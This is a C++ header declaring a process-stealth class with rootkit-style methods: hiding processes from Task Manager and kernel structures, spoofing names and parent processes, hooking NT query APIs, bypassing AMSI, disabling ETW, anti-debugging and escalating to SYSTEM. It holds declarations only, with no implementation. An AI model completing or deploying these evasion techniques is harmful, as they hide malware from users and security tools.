#ifndef PROCESS_STEALTH_H
#define PROCESS_STEALTH_H

#include "../utils/cross_platform.h"
#include <string>
#include <vector>

class ProcessStealth {
public:
    ProcessStealth();
    ~ProcessStealth();
    
    // Process hiding techniques
    bool HideProcessFromTaskManager(DWORD processId);
    bool HideProcessFromPEB(DWORD processId);
    bool HideProcessFromEPROCESS(DWORD processId);
    
    // Process name manipulation
    bool ChangeProcessName(DWORD processId, const std::string& newName);
    bool SpoofProcessPath(DWORD processId, const std::string& fakePath);
    
    // Advanced stealth techniques
    bool HookNtQuerySystemInformation();
    bool HookNtQueryInformationProcess();
    bool InstallKernelModeHook();
    
    // Parent process spoofing
    bool SpoofParentProcess(DWORD targetPid, DWORD spoofParentPid);
    
    // AMSI and ETW bypasses
    bool BypassAMSI();
    bool DisableETW();
    
    // Anti-debugging techniques
    bool EnableAntiDebug();
    bool HideFromDebuggers();
    
    // Process privileges
    bool ElevateToSystem();
    bool AcquireDebugPrivilege();
    
private:
    // Internal hooking functions
    static NTSTATUS WINAPI HookedNtQuerySystemInformation(
        ULONG SystemInformationClass,
        PVOID SystemInformation,
        ULONG SystemInformationLength,
        PULONG ReturnLength
    );
    
    static NTSTATUS WINAPI HookedNtQueryInformationProcess(
        HANDLE ProcessHandle,
        ULONG ProcessInformationClass,
        PVOID ProcessInformation,
        ULONG ProcessInformationLength,
        PULONG ReturnLength
    );
    
    // Utility functions
    bool InstallInlineHook(PVOID targetFunction, PVOID hookFunction, PVOID* originalFunction);
    bool RemoveInlineHook(PVOID targetFunction, PVOID originalFunction);
    PVOID GetNtdllFunction(const char* functionName);
    
    // Memory protection
    bool ProtectMemoryRegion(PVOID address, SIZE_T size, DWORD protection);
    
    std::vector<DWORD> m_hiddenProcesses;
    bool m_hooksInstalled;
};

// Kernel mode communication structures
typedef struct _KERNEL_HIDE_REQUEST {
    DWORD ProcessId;
    BOOLEAN Hide;
} KERNEL_HIDE_REQUEST, *PKERNEL_HIDE_REQUEST;

#endif // PROCESS_STEALTH_H
